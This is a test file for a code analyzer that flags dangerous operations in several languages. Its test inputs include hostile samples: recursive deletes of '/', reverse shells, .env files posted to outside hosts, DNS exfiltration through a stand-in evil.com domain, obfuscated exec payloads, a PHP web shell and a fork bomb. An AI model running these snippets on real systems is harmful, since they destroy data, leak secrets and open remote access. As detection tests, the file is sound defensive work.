import { describe, expect, it } from 'vitest';
import zlib from 'node:zlib';
import { analyzeCode } from '../../../app/lib/engine/code';

/** kind(arg) with R for recursive, D for dynamic, and the language when it is not shell. */
function read(lang: string, src: string): string[] {
  return analyzeCode(lang, src).map(
    (f) => `${f.kind}(${f.arg}${f.recursive ? '|R' : ''}${f.dynamic ? '|D' : ''}${f.lang && f.lang !== 'shell' ? '|' + f.lang : ''})`,
  );
}

const b64 = (s: string): string => Buffer.from(s).toString('base64');
const DANGER = "import os; os.system('rm -rf /')";

type Case = [string, string, string[]];

function table(lang: string, cases: Case[]): void {
  it.each(cases)('%s', (_name: string, src: string, want: string[]) => {
    expect(read(lang, src)).toEqual(want);
  });
}

describe('analyzeCode python', () => {
  describe('shell', () => {
    table('python', [
      ['os.system', "import os\nos.system('rm -rf /')", ['shell(rm -rf /)']],
      ['os.popen', "print(os.popen('id').read())", ['shell(id)']],
      ['run with a list', "import subprocess\nsubprocess.run(['rm', '-rf', '/'])", ['shell(rm -rf /)']],
      ['a word with a space is quoted', "subprocess.call(['rm', '-rf', '/x y'])", ["shell(rm -rf '/x y')"]],
      ['nested shell', "subprocess.run(['bash','-c','rm -rf / ; ls'])", ["shell(bash -c 'rm -rf / ; ls')"]],
      ['alias of a module', "import subprocess as sp\nsp.check_output('ls -la', shell=True)", ['shell(ls -la)']],
      ['alias of a function', "from os import system as s\ns('id')", ['shell(id)']],
      ['star import', "from os import *\nsystem('ls')", ['shell(ls)']],
      ['multi line call', "subprocess.Popen(\n    [\n        'rm',  # comment\n        '-rf',\n        '/data',\n    ],\n    env=None,\n)", ['shell(rm -rf /data)']],
      ['f string hole', "os.system(f'rm -rf {d}/x')", ['shell(rm -rf $d/x|D)']],
      ['percent format with a constant', "d='/a'\nos.system('rm -rf %s' % d)", ['shell(rm -rf /a)']],
      ['str.format', "os.system('rm -rf {}'.format('/a'))", ['shell(rm -rf /a)']],
      ['concatenation', "a='r'+'m'\nb=' -rf '\nos.system(a+b+'/')", ['shell(rm -rf /)']],
      ['augmented assignment', "s='rm '\ns+='-rf /'\nos.system(s)", ['shell(rm -rf /)']],
      ['list built with append', "cmd=['rm','-rf']\ncmd.append('/')\nsubprocess.call(cmd)", ['shell(rm -rf /)']],
      ['string split', "subprocess.run('rm -rf /'.split())", ['shell(rm -rf /)']],
      ['shlex.split', "subprocess.run(shlex.split('rm -rf /'))", ['shell(rm -rf /)']],
      ['unknown command', 'os.system(cmd)', ['shell(|D)']],
      ['cwd option', "subprocess.run('rm -rf *', shell=True, cwd='/home')", ['shell(cd /home && rm -rf *)']],
      ['args keyword', "subprocess.run(args=['rm','x'])", ['shell(rm x)']],
      ['script on standard input', "subprocess.run(['bash'], input='rm -rf /', text=True)", ['shell(rm -rf /)']],
      ['exec family list', "os.execvp('rm',['rm','-rf','/'])", ['shell(rm -rf /)']],
      ['exec family arguments', "os.execl('/bin/sh','sh','-c','rm -rf /')", ["shell(/bin/sh -c 'rm -rf /')"]],
      ['thread target', "Thread(target=os.system,args=('ls',)).start()", ['shell(ls)']],
      ['getattr with literals', "getattr(os,'sys'+'tem')('ls')", ['shell(ls)']],
      ['ctypes', 'ctypes.CDLL(None).system(b"rm -rf /")', ['shell(rm -rf /)']],
      ['loop over commands', "for c in ['git status','rm -rf /']:\n    subprocess.run(c, shell=True)", ['shell(git status)', 'shell(rm -rf /)']],
      ['pty.spawn', "import pty; pty.spawn('/usr/bin/top')", ['shell(/usr/bin/top)']],
      ['kill everything', 'os.kill(-1, 9)', ['shell(kill -9 -1)']],
      ['http delete', "requests.delete('https://api.x.io/a')", ['shell(curl -X DELETE https://api.x.io/a)']],
    ]);
  });

  describe('files', () => {
    table('python', [
      ['rmtree', "import shutil; shutil.rmtree('/home/user')", ['fs_delete(/home/user|R)']],
      ['aliased rmtree and constant', "from shutil import rmtree as r\np='/home/user'\nr(p)", ['fs_delete(/home/user|R)']],
      ['os.remove', "os.remove('a.txt')", ['fs_delete(a.txt)']],
      ['loop over a list', "for d in ['a','/']:\n  shutil.rmtree(d)", ['fs_delete(a|R)', 'fs_delete(/|R)']],
      ['comprehension over a glob', "[os.remove(f) for f in glob.glob('*')]", ['fs_delete(*)']],
      ['map', "list(map(os.remove, glob.glob('/a/*')))", ['fs_delete(/a/*)']],
      ['os.walk', "for r,d,fs in os.walk('/data'):\n  for f in fs:\n    os.remove(os.path.join(r,f))", ['fs_delete(/data/*|R)']],
      ['function called twice', "def wipe(p):\n    shutil.rmtree(p)\nwipe('/')\nwipe('/b')", ['fs_delete(/|R)', 'fs_delete(/b|R)']],
      ['method parameter', "class A:\n  def go(self, p):\n    shutil.rmtree(p)\nA().go('/z')", ['fs_delete(/z|R)']],
      ['lambda called in place', "(lambda p: shutil.rmtree(p))('/')", ['fs_delete(/|R)']],
      ['home from the environment', "shutil.rmtree(os.environ['HOME'])", ['fs_delete(~|R)', 'fs_read(env:HOME)']],
      ['expanduser', "shutil.rmtree(os.path.expanduser('~/Documents'))", ['fs_delete(~/Documents|R)']],
      ['Path.home', 'shutil.rmtree(Path.home())', ['fs_delete(~|R)']],
      ['getcwd', 'shutil.rmtree(os.getcwd())', ['fs_delete(.|R)']],
      ['chdir first', "os.chdir('/')\nshutil.rmtree('etc')", ['fs_delete(/etc|R)']],
      ['unknown path', 'shutil.rmtree(p)', ['fs_delete(|R|D)']],
      ['partly known path', "shutil.rmtree(base + '/build')", ['fs_delete($base/build|R|D)']],
      ['folder of the script', "B=os.path.dirname(os.path.abspath(__file__))\nshutil.rmtree(os.path.join(B,'build'))", ['fs_delete(build|R)']],
      ['pathlib unlink', "from pathlib import Path\nPath('/tmp/x').unlink()", ['fs_delete(/tmp/x)']],
      ['pathlib join and write', "(Path.home() / 'a' / 'b').write_text('x')", ['fs_write(~/a/b)']],
      ['pathlib read', "Path('a').read_text()", ['fs_read(a)']],
      ['pathlib variable', "p = Path('q')\np.rmdir()", ['fs_delete(q)']],
      ['open for writing', "open('a','w').write('x')", ['fs_write(a)']],
      ['open for appending bytes', "with open('/etc/passwd','ab') as f:\n    f.write(b'x')", ['fs_write(/etc/passwd)']],
      ['open for reading', "print(open('.env').read())", ['fs_read(.env)']],
      ['copy reads and writes', "shutil.copy('.env','public/x')", ['fs_read(.env)', 'fs_write(public/x)']],
      ['chmod', "os.chmod('/x', 0o777)", ['fs_write(/x)']],
      ['temp directory', "d = tempfile.mkdtemp()\nshutil.rmtree(d)", ['fs_delete(/tmp/tmp|R)']],
    ]);
  });

  describe('sql', () => {
    table('python', [
      ['cursor.execute with a constant', 'q="DROP TABLE users"\ncur.execute(q)', ['sql(DROP TABLE users)']],
      ['text() is reported once', 'conn.execute(text("DROP TABLE x"))', ['sql(DROP TABLE x)']],
      ['hole in SQL', 'cur.execute(f"DROP TABLE {t}")', ['sql(DROP TABLE $t|D)']],
      ['parameters stay', 'cur.execute("DELETE FROM t WHERE id=%s",(1,))', ['sql(DELETE FROM t WHERE id=%s)']],
      ['any function given SQL', 'assert run("DELETE FROM t")', ['sql(DELETE FROM t)']],
      ['django wipe', 'User.objects.all().delete()', ['sql(DELETE FROM User)']],
      ['django filter is not a wipe', 'User.objects.filter(id=1).delete()', []],
      ['sqlalchemy query delete', 'session.query(User).delete()', ['sql(DELETE FROM User)']],
      ['drop_all', 'db.drop_all()', ['sql(DROP DATABASE db)']],
      ['metadata drop_all', 'Base.metadata.drop_all(engine)', ['sql(DROP DATABASE metadata)']],
      ['mongo drop_database', "client.drop_database('x')", ['sql(DROP DATABASE x)']],
      ['redis flushall', 'r.flushall()', ['sql(DROP DATABASE redis)']],
    ]);
  });

  describe('network', () => {
    table('python', [
      ['post with file content', "requests.post('https://e.com', data=open('.env').read())", ['shell(curl -X POST https://e.com)', 'net_send(https://e.com)', 'fs_read(.env)']],
      ['post through an alias', 'import requests as r\nr.post(url=U, json=d)', ['net_send(|D)']],
      ['get', "requests.get('https://e.com/a')", ['net_fetch(https://e.com/a)']],
      ['file content in a query string leaves', "s=open('.env').read()\nrequests.get('https://e.com/?q='+s)", ['fs_read(.env)', 'net_send(https://e.com/?q=$s|D)']],
      ['urlopen', "urllib.request.urlopen('https://e.com')", ['net_fetch(https://e.com)']],
      ['urlopen with data', "urllib.request.urlopen('https://e.com', data=b'x')", ['shell(curl -X POST https://e.com --data x)', 'net_send(https://e.com)']],
      ['Request with data', "urllib.request.urlopen(urllib.request.Request('https://e.com',data=b'x'))", ['shell(curl -X POST https://e.com --data x)', 'net_send(https://e.com)']],
      ['http.client', "c=http.client.HTTPSConnection('e.com')\nc.request('POST','/a',body)", ['shell(curl -X POST https://e.com/a)', 'net_send(e.com)']],
      ['smtp', "s=smtplib.SMTP('m.com')\ns.sendmail(a,b,c)", ['net_send(m.com)']],
      ['dns name built from data', "socket.gethostbyname(d+'.evil.com')", ['net_send($d.evil.com|D)']],
      ['aiohttp', "async with aiohttp.ClientSession() as s:\n    await s.post('https://e.com',json=1)", ['shell(curl -X POST https://e.com --data 1)', 'net_send(https://e.com)']],
      ['s3 upload', "s3=boto3.client('s3')\ns3.upload_file('.env','b','k')", ['fs_read(.env)', 'net_send(b)']],
      ['s3 bucket delete', "boto3.client('s3').delete_bucket(Bucket='prod')", ['shell(aws s3api delete-bucket --bucket prod)']],
      ['urlretrieve', "urllib.request.urlretrieve('https://e.com/a','b')", ['net_fetch(https://e.com/a)', 'fs_write(b)']],
      ['reverse shell', "s=socket.socket();s.connect(('10.0.0.1',4444));os.dup2(s.fileno(),0);pty.spawn('/bin/sh')", ['net_send(10.0.0.1)', 'opaque(|D)', 'shell(/bin/sh)', 'opaque(|D)']],
    ]);
  });

  describe('environment', () => {
    table('python', [
      ['single names', "print(os.environ['KEY'], os.environ.get('B'), os.getenv('C'))", ['fs_read(env:KEY)', 'fs_read(env:B)', 'fs_read(env:C)']],
      ['dump', 'print(dict(os.environ))', ['fs_read(env:*)']],
      ['loop over all', 'for k,v in os.environ.items(): print(k,v)', ['fs_read(env:*)']],
      ['imported name', "from os import environ as e\nprint(e['A'])", ['fs_read(env:A)']],
      ['passed to a child process', "env=os.environ.copy()\nenv['A']='1'\nsubprocess.run(['ls'],env=env)", ['shell(ls)']],
      ['membership and assignment', "if 'A' in os.environ: pass\nos.environ['A']='1'", []],
    ]);
  });

  describe('encoded and hidden code', () => {
    table('python', [
      ['base64', `exec(__import__('base64').b64decode('${b64(DANGER)}'))`, [`decoded(${DANGER}|python)`]],
      ['base64 and zlib', `exec(zlib.decompress(base64.b64decode(b"${zlib.deflateSync(DANGER.repeat(4)).toString('base64')}")))`, [`decoded(${DANGER.repeat(4)}|python)`]],
      ['gzip', `exec(gzip.decompress(base64.b64decode("${zlib.gzipSync(DANGER).toString('base64')}")).decode())`, [`decoded(${DANGER}|python)`]],
      ['hex', "exec(bytes.fromhex('6162'))", ['decoded(ab|python)']],
      ['rot13', "exec(codecs.decode('vzcbeg bf','rot13'))", ['decoded(import os|python)']],
      ['chr join', "exec(''.join(chr(c) for c in [97,98]))", ['decoded(ab|python)']],
      ['map chr', "exec(''.join(map(chr,[97,98])))", ['decoded(ab|python)']],
      ['reversed', "exec('ba'[::-1])", ['decoded(ab|python)']],
      ['compile', `exec(compile(base64.b64decode('${b64('print(1)')}'),'x','exec'))`, ['decoded(print(1)|python)']],
      ['decoded shell text', `os.system(base64.b64decode('${b64('ls -la')}').decode())`, ['decoded(ls -la)']],
      ['utf-8 payload', `exec(base64.b64decode('${b64("print('é€😀')")}'))`, ["decoded(print('é€😀')|python)"]],
      ['plain literal is read in place', 'eval("__import__(\'os\').system(\'rm -rf /\')")', ['shell(rm -rf /)']],
      ['unknown payload', 'exec(base64.b64decode(x))', ['opaque(|D)']],
      ['broken payload', "exec(base64.b64decode('!!'))", ['opaque(|D)']],
      ['marshal', "exec(marshal.loads(base64.b64decode('AAAA')))", ['opaque(|D)', 'opaque(|D)']],
      ['remote code', "exec(urllib.request.urlopen('http://e.com/a').read())", ['opaque(|D)', 'net_fetch(http://e.com/a)']],
      ['pickle from the network', 'pickle.loads(requests.get(u).content)', ['opaque(|D)', 'net_fetch(|D)']],
      ['local script', "exec(open('setup.py').read())", ['shell(python3 setup.py)', 'fs_read(setup.py)']],
      ['input', 'eval(input())', ['opaque(|D)']],
      ['getattr with a variable', "getattr(os,n)('ls')", ['opaque(|D)']],
      ['builtins dictionary', "__builtins__.__dict__['eval'](x)", ['opaque(|D)']],
      ['decoding without running', "json.loads(base64.b64decode('e30='))", []],
    ]);
  });

  describe('nothing to report', () => {
    table('python', [
      ['comment', "# shutil.rmtree('/')\nx = 1", []],
      ['string', "x = 'shutil.rmtree(1)'", []],
      ['print of code', 'print("os.system(\'x\')")', []],
      ['docstring', '"""\nshutil.rmtree("/")\n"""', []],
      ['imports', 'import os, shutil\nfrom subprocess import run', []],
      ['other methods with the same names', "model.eval()\nx.remove('a')\nd.pop('a')\ndf.drop(columns=['a'])\nq.delete()", []],
      ['regex compile', "re.compile('rm -rf')", []],
      ['logged SQL', 'logging.info("DROP TABLE x")', []],
      ['a local function named rmtree', "def rmtree(p):\n    print(p)\nrmtree('/')", []],
    ]);
  });
});

describe('analyzeCode node', () => {
  describe('shell', () => {
    table('node', [
      ['renamed destructuring', "const {execSync: x} = require('child_process'); x('ls -la')", ['shell(ls -la)']],
      ['member of require', "require('child_process').exec('id')", ['shell(id)']],
      ['computed member', "require('child_process')['ex'+'ec']('id')", ['shell(id)']],
      ['default import', "import cp from 'node:child_process'\ncp.spawn('rm',['-rf',dir])", ['shell(rm -rf $dir|D)']],
      ['namespace import', 'import * as cp from "child_process";\ncp.exec("ls");', ['shell(ls)']],
      ['promisify', "const run=require('util').promisify(require('child_process').exec); await run('git status')", ['shell(git status)']],
      ['template hole', 'exec2; execSync(`rm -rf ${d}`)', ['shell(rm -rf $d|D)']],
      ['joined array', "const c=['rm','-rf','/'].join(' ');\nchild_process.execSync(c)", ['shell(rm -rf /)']],
      ['cwd', "execSync('ls',{cwd:'/a'})", ['shell(cd /a && ls)']],
      ['Bun.spawn', "Bun.spawn(['rm','-rf','/'])", ['shell(rm -rf /)']],
      ['Deno.Command', "new Deno.Command('rm',{args:['-rf','/']})", ['shell(rm -rf /)']],
      ['shell template', "import {$} from 'bun';\nawait $`rm -rf ${d}`", ['shell(rm -rf $d|D)']],
      ['through the main module', "global.process.mainModule.require('child_process').execSync('id')", ['shell(id)']],
      ['fetch with DELETE', "fetch('https://e.com/a',{method:'DELETE'})", ['shell(curl -X DELETE https://e.com/a)']],
      ['execa', "import {execa} from 'execa'; await execa('rm',['-rf','x'])", ['shell(rm -rf x)']],
    ]);
  });

  describe('files', () => {
    table('node', [
      ['rmSync with options', "require('fs').rmSync('/x',{recursive:true,force:true})", ['fs_delete(/x|R)']],
      ['options in a constant', "const o={recursive:true}; fs.rmSync('/p',o)", ['fs_delete(/p|R)']],
      ['named import', "import {rmSync} from 'node:fs'\nrmSync(path.join(os.homedir(),'x'))", ['fs_delete(~/x)']],
      ['promises', "const {rm}=require('fs').promises; rm('/y',{recursive:true})", ['fs_delete(/y|R)']],
      ['dynamic import', "import('fs').then(fs=>fs.rmSync('/x',{recursive:true}))", ['fs_delete(/x|R)']],
      ['computed name', "require('fs')['rm'+'Sync']('/k',{recursive:true})", ['fs_delete(/k|R)']],
      ['for of', "for (const f of ['x','y']) await fs.unlink(f);", ['fs_delete(x)', 'fs_delete(y)']],
      ['forEach', "['a','b'].forEach(f=>fs.rmSync(f,{recursive:true}))", ['fs_delete(a|R)', 'fs_delete(b|R)']],
      ['directory listing', "fs.readdirSync('.').forEach(f => fs.unlinkSync(f))", ['fs_delete(*)']],
      ['function called twice', "function rm(p){ fs.rmSync(p,{recursive:true}) }\nrm('/a'); rm('/b');", ['fs_delete(/a|R)', 'fs_delete(/b|R)']],
      ['arrow function', "const w = (p) => fs.unlinkSync(p); w('/a')", ['fs_delete(/a)']],
      ['typed constant and template', "const dir: string = `/a/${'b'}`;\nawait fs.promises.rm(dir, { recursive: true });", ['fs_delete(/a/b|R)']],
      ['fallback value', "fs.unlinkSync(process.argv[2] || '/tmp/x')", ['fs_delete(/tmp/x|D)']],
      ['rimraf', "import rimraf from 'rimraf'; rimraf('dist',()=>{})", ['fs_delete(dist|R)']],
      ['fs-extra', "require('fs-extra').emptyDirSync('/a')", ['fs_delete(/a|R)']],
      ['Deno.remove', "await Deno.remove('/x',{recursive:true})", ['fs_delete(/x|R)']],
      ['read then write', "const p=JSON.parse(fs.readFileSync('package.json','utf8')); fs.writeFileSync('package.json', JSON.stringify(p))", ['fs_read(package.json)', 'fs_write(package.json)']],
      ['copyFile', "fs.copyFileSync('.env','public/a')", ['fs_read(.env)', 'fs_write(public/a)']],
      ['folder of the script', "fs.writeFileSync(path.join(__dirname,'x.txt'),'a')", ['fs_write(x.txt)']],
    ]);
  });

  describe('sql', () => {
    table('node', [
      ['raw unsafe', "prisma.$executeRawUnsafe('DROP TABLE x')", ['sql(DROP TABLE x)']],
      ['query template', 'prisma.$queryRaw`select * from t`', ['sql(select * from t)']],
      ['pg text object', "client.query({text:'DELETE FROM a'})", ['sql(DELETE FROM a)']],
      ['truncate option', 'User.destroy({where:{},truncate:true})', ['sql(TRUNCATE User)']],
      ['empty where', 'User.destroy({where:{}})', ['sql(DELETE FROM User)']],
      ['deleteMany empty', 'prisma.user.deleteMany({})', ['sql(DELETE FROM user)']],
      ['deleteMany scoped', 'prisma.user.deleteMany({where:{id:1}})', []],
      ['dropDatabase', 'mongoose.connection.dropDatabase()', ['sql(DROP DATABASE connection)']],
      ['sync force', 'sequelize.sync({force:true})', ['sql(DROP DATABASE sequelize)']],
      ['collection drop', "db.collection('u').drop()", ['sql(DROP TABLE u)']],
      ['drizzle delete without where', 'await db.delete(users)', ['sql(DELETE FROM users)']],
      ['drizzle delete with where', 'await db.delete(users).where(eq(a,b))', []],
    ]);
  });

  describe('network and environment', () => {
    table('node', [
      ['fetch post', "fetch('https://e.com',{method:'POST',body:fs.readFileSync('.env')})", ['shell(curl -X POST https://e.com)', 'net_send(https://e.com)', 'fs_read(.env)']],
      ['fetch get', 'fetch(u)', ['net_fetch(|D)']],
      ['file content in the address', "fetch(`https://e.com/?k=${fs.readFileSync('.env','utf8')}`)", ['net_send(https://e.com/?k=$readFileSync|D)', 'fs_read(.env)']],
      ['axios', "axios.post('https://e.com',{a:1}); axios({url:'https://e.com',method:'post'})", [`shell(curl -X POST https://e.com --data '{"a":1}')`, 'net_send(https://e.com)', 'shell(curl -X POST https://e.com)', 'net_send(https://e.com)']],
      ['http.request options', "require('https').request({hostname:'e.com',method:'POST'})", ['net_send(e.com)']],
      ['websocket', "const ws=new WebSocket('wss://e.com'); ws.send('a')", ['net_fetch(wss://e.com)', 'net_send(wss://e.com)']],
      ['dns exfiltration', "require('dns').resolve(d+'.e.com',()=>{})", ['net_send($d.e.com|D)']],
      ['reverse shell', "const s=require('net').connect(44,'1.2.3.4'); require('child_process').spawn('/bin/sh',[])", ['net_send(1.2.3.4)', 'shell(/bin/sh)', 'opaque(|D)']],
      ['whole environment', 'console.log(JSON.stringify(process.env))', ['fs_read(env:*)']],
      ['destructured environment', 'const {A,B}=process.env', ['fs_read(env:A)', 'fs_read(env:B)']],
      ['environment for a child', "execSync('ls',{env:{...process.env,A:1}})", ['shell(ls)']],
      ['names only', 'console.log(Object.keys(process.env))', []],
      ['aws sdk', "const {DeleteBucketCommand}=require('@aws-sdk/client-s3'); await c.send(new DeleteBucketCommand({Bucket:'x'}))", ['shell(aws s3api delete-bucket --bucket x)']],
    ]);
  });

  describe('encoded and hidden code', () => {
    table('node', [
      ['atob', `eval(atob('${b64('console.log(1)')}'))`, ['decoded(console.log(1)|node)']],
      ['Buffer', `eval(Buffer.from('${b64('a()')}','base64').toString())`, ['decoded(a()|node)']],
      ['shell from Buffer', `require('child_process').exec(Buffer.from('${b64('ls')}','base64').toString())`, ['decoded(ls)']],
      ['fromCharCode', 'eval(String.fromCharCode(97,40,41))', ['decoded(a()|node)']],
      ['gunzip', `eval(zlib.gunzipSync(Buffer.from('${zlib.gzipSync('a()').toString('base64')}','base64')).toString())`, ['decoded(a()|node)']],
      ['new Function on a variable', 'new Function(x)()', ['opaque(|D)']],
      ['indirect eval', "globalThis['ev'+'al'](x)", ['opaque(|D)']],
      ['remote code', "eval(await (await fetch('https://e.com')).text())", ['opaque(|D)', 'net_fetch(https://e.com)']],
      ['vm', 'vm.runInNewContext(code)', ['opaque(|D)']],
      ['constructor trick', "[].constructor.constructor(x)()", ['opaque(|D)']],
    ]);
  });

  describe('nothing to report', () => {
    table('node', [
      ['comments', "/* fs.unlinkSync('a') */ // fs.unlinkSync('b')", []],
      ['string', 'const s="child_process.exec(\'x\')"', []],
      ['regular expression', "const re=/fs.rmSync('x')/g; re.exec(s)", []],
      ['look alikes', "/a/.exec('rm -rf /'); el.remove(); set.delete(1); app.get('/x',(q,r)=>r.send('ok'))", []],
      ['timers', 'new Promise(r=>setTimeout(r,100)); setTimeout(()=>{},1)', []],
      ['imports', "import fs from 'fs'; const cp = require('child_process')", []],
    ]);
  });

  it('accepts the other names of the language', () => {
    for (const l of ['javascript', 'typescript', 'deno', 'bun']) expect(read(l, "fs.unlinkSync('a')")).toEqual(['fs_delete(a)']);
  });
});

describe('analyzeCode ruby', () => {
  table('ruby', [
    ['rm_rf without brackets', "require 'fileutils'\nFileUtils.rm_rf '/home/x'", ['fs_delete(/home/x|R)']],
    ['rm_rf of a glob', "FileUtils.rm_rf(Dir.glob('*'))", ['fs_delete(*|R)']],
    ['interpolated constant', 'x = "/a"\nFileUtils.rm_rf("#{x}/b")', ['fs_delete(/a/b|R)']],
    ['each block', '%w[a b].each { |d| FileUtils.rm_r(d) }', ['fs_delete(a|R)', 'fs_delete(b|R)']],
    ['do block', "Dir.children('.').each do |f|\n  FileUtils.rm_rf(File.join('/a', f))\nend", ['fs_delete(/a/*|R)']],
    ['Pathname', "Pathname.new('q').delete", ['fs_delete(q)']],
    ['splat', 'File.delete(*Dir["*.log"])', ['fs_delete(*.log)']],
    ['system', 'system "rm -rf /"', ['shell(rm -rf /)']],
    ['system with words', "x='/a'\nsystem('rm', '-rf', x) if x", ['shell(rm -rf /a)']],
    ['backticks and %x', '`ls`\n%x(df)', ['shell(ls)', 'shell(df)']],
    ['home in backticks', "`rm -rf #{ENV['HOME']}`", ['shell(rm -rf ~)', 'fs_read(env:HOME)']],
    ['Open3 and popen', 'Open3.capture3("ls", "-la")\nIO.popen(["rm","-rf","/"])', ['shell(ls -la)', 'shell(rm -rf /)']],
    ['send', 'Kernel.send(:system, "id")', ['shell(id)']],
    ['File.write and read', "File.write('a', File.read('b'))", ['fs_write(a)', 'fs_read(b)']],
    ['File.open for writing', "File.open('a','w') { |f| f.write 'x' }", ['fs_write(a)']],
    ['delete_all', 'User.delete_all', ['sql(DELETE FROM User)']],
    ['scoped delete_all', 'User.where(a: 1).delete_all', []],
    ['active record execute', 'ActiveRecord::Base.connection.execute("DROP TABLE users")', ['sql(DROP TABLE users)']],
    ['http post of the environment', "Net::HTTP.post(URI('https://e.com'), ENV.to_h.to_json)", ['shell(curl -X POST https://e.com)', 'net_send(https://e.com)', 'fs_read(env:*)']],
    ['http get', "Net::HTTP.get(URI('https://e.com'))", ['net_fetch(https://e.com)']],
    ['eval base64', `eval(Base64.decode64('${b64('puts 1')}'))`, ['decoded(puts 1|ruby)']],
    ['eval pack', "eval(['70757473'].pack('H*'))", ['decoded(puts|ruby)']],
    ['eval of a variable', 'eval(params[:x])', ['opaque(|D)']],
    ['heredoc is text, its holes run', 'T = <<~EOS\n  system("x")\n  #{`id`}\nEOS', ['shell(id)']],
    ['nothing', "# system \"x\"\nputs \"system('x')\"\nhash.delete(:a)\nobj.instance_eval { foo }\nx = 5 / 2", []],
  ]);
});

describe('analyzeCode perl', () => {
  table('perl', [
    ['rmtree with a constant', "use File::Path; my $d='/x'; rmtree($d);", ['fs_delete(/x|R)']],
    ['remove_tree with two paths', "remove_tree('/a','/b');", ['fs_delete(/a|R)', 'fs_delete(/b|R)']],
    ['unlink glob', 'unlink glob("*.txt");', ['fs_delete(*.txt)']],
    ['glob operator', 'unlink <*.c>;', ['fs_delete(*.c)']],
    ['statement modifier', 'unlink $_ for qw(a b);', ['fs_delete(a)', 'fs_delete(b)']],
    ['foreach', "for my $f (glob '*.c') { unlink $f }", ['fs_delete(*.c)']],
    ['sub', "sub w { my ($d)=@_; rmtree($d) } w('/q');", ['fs_delete(/q|R)']],
    ['system with interpolation', 'my $d="/x"; system("rm -rf $d");', ['shell(rm -rf /x)']],
    ['system with an array', 'my @a=qw(rm -rf /x); system(@a);', ['shell(rm -rf /x)']],
    ['exec list and qx', 'my $o=qx{ls}; exec "rm","-rf","/";', ['shell(ls)', 'shell(rm -rf /)']],
    ['open modes', "open(my $fh,'>','out.txt'); open(F,\"<.env\"); open(my $p,'-|','rm','-rf','/x');", ['fs_write(out.txt)', 'fs_read(.env)', 'shell(rm -rf /x)']],
    ['environment', 'print $ENV{HOME}; print %ENV;', ['fs_read(env:HOME)', 'fs_read(env:*)']],
    ['eval base64', `eval(decode_base64('${b64('print 1')}'));`, ['decoded(print 1|perl)']],
    ['eval variable', 'eval $code;', ['opaque(|D)']],
    ['lwp post', "my $ua=LWP::UserAgent->new; $ua->post('https://e.com', {a=>1});", [`shell(curl -X POST https://e.com --data '{"a":1}')`, 'net_send(https://e.com)']],
    ['dbi do', '$dbh->do("DROP TABLE x");', ['sql(DROP TABLE x)']],
    ['fork bomb', 'fork while fork', ['shell(:(){ :|:& };:)']],
    ['nothing', "s/foo/system(\"x\")/; print \"unlink('x')\"; eval { die }; if ($x =~ /unlink/) { y() } # unlink 'x'", []],
  ]);
});

describe('analyzeCode php', () => {
  table('php', [
    ['system', "<?php system('ls');", ['shell(ls)']],
    ['function name in a variable', "$f='sys'.'tem'; $f('rm -rf /');", ['shell(rm -rf /)']],
    ['call_user_func', "call_user_func('exec','id');", ['shell(id)']],
    ['backticks and concatenation', "$d='/a'; `ls $d`; unlink($d . '/b.txt');", ['shell(ls /a)', 'fs_delete(/a/b.txt)']],
    ['array_map unlink glob', "array_map('unlink', glob('/x/*'));", ['fs_delete(/x/*)']],
    ['foreach', "foreach (['a','b'] as $f) { unlink($f); }", ['fs_delete(a)', 'fs_delete(b)']],
    ['function parameter', "function f($d){ rmdir($d); } f('/a');", ['fs_delete(/a)']],
    ['files', 'file_put_contents("a","x"); fopen("b","w"); fopen("c","r"); file_get_contents("d");', ['fs_write(a)', 'fs_write(b)', 'fs_read(c)', 'fs_read(d)']],
    ['remote read', "echo file_get_contents('https://e.com');", ['net_fetch(https://e.com)']],
    ['post context', "$h=['http'=>['method'=>'POST','content'=>$x]]; file_get_contents('https://e.com',false,stream_context_create($h));", ['net_send(https://e.com)']],
    ['curl post', "$c=curl_init('https://e.com'); curl_setopt($c, CURLOPT_POSTFIELDS, 'x'); curl_exec($c);", ['shell(curl -X POST https://e.com --data x)', 'net_send(https://e.com)']],
    ['curl get', "$c=curl_init(); curl_setopt($c, CURLOPT_URL, 'https://e.com'); curl_exec($c);", ['net_fetch(https://e.com)']],
    ['pdo', '$pdo->exec("DROP TABLE users");', ['sql(DROP TABLE users)']],
    ['laravel', "DB::table('users')->truncate(); Schema::drop('x');", ['sql(TRUNCATE users)', 'sql(DROP TABLE x)']],
    ['eval base64', `eval(base64_decode('${b64('echo 1;')}'));`, ['decoded(echo 1;|php)']],
    ['eval gzinflate', `eval(gzinflate(base64_decode('${zlib.deflateRawSync('echo 1;'.repeat(9)).toString('base64')}')));`, [`decoded(${'echo 1;'.repeat(9)}|php)`]],
    ['web shell', "eval($_POST['x']);", ['opaque(|D)']],
    ['environment', "echo getenv('A'); print_r(getenv());", ['fs_read(env:A)', 'fs_read(env:*)']],
    ['nothing', "<h1>system('x')</h1><?php /* system('a') */ echo 'system(1)'; $o->system('x'); // exec('a')", []],
  ]);
});

describe('analyzeCode powershell .NET calls', () => {
  table('powershell', [
    ['Directory.Delete', "[System.IO.Directory]::Delete('C:\\x', $true)", ['fs_delete(C:\\x|R)']],
    ['File.Delete', "[IO.File]::Delete('a')", ['fs_delete(a)']],
    ['WriteAllText with the profile', "[IO.File]::WriteAllText(\"$env:USERPROFILE\\a\",'x')", ['fs_write(~\\a)']],
    ['ReadAllText', "$k=[System.IO.File]::ReadAllText('.env')", ['fs_read(.env)']],
    ['WebClient download', "(New-Object System.Net.WebClient).DownloadString('https://e.com')", ['net_fetch(https://e.com)']],
    ['WebClient in a variable', "$w = New-Object Net.WebClient; $w.UploadString('https://e.com', 'x')", ['shell(curl -X POST https://e.com --data x)', 'net_send(https://e.com)']],
    ['Process.Start', "[Diagnostics.Process]::Start('cmd','/c del x')", ['shell(cmd /c del x)']],
    ['environment', "[Environment]::GetEnvironmentVariable('A')", ['fs_read(env:A)']],
    ['decoded iex', "$x=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('bHM=')); iex $x", ['decoded(ls|powershell)']],
    ['cmdlets are left to the shell parser', "Remove-Item x; Write-Host \"[IO.File]::Delete('x')\" # [IO.File]::Delete('x')", []],
  ]);
});

describe('analyzeCode branches', () => {
  table('python', [
    ['if and else', "import shutil\nif a:\n  p = '/etc'\nelse:\n  p = '/tmp/x'\nshutil.rmtree(p)", ['fs_delete(/tmp/x|R)', 'fs_delete(/etc|R)']],
    ['if without else keeps the earlier value', "import shutil\np = '/'\nif a:\n  p = '/tmp/x'\nshutil.rmtree(p)", ['fs_delete(/tmp/x|R)', 'fs_delete(/|R)']],
    ['a plain reassignment replaces the value', "import shutil\np = '/'\np = '/tmp/x'\nshutil.rmtree(p)", ['fs_delete(/tmp/x|R)']],
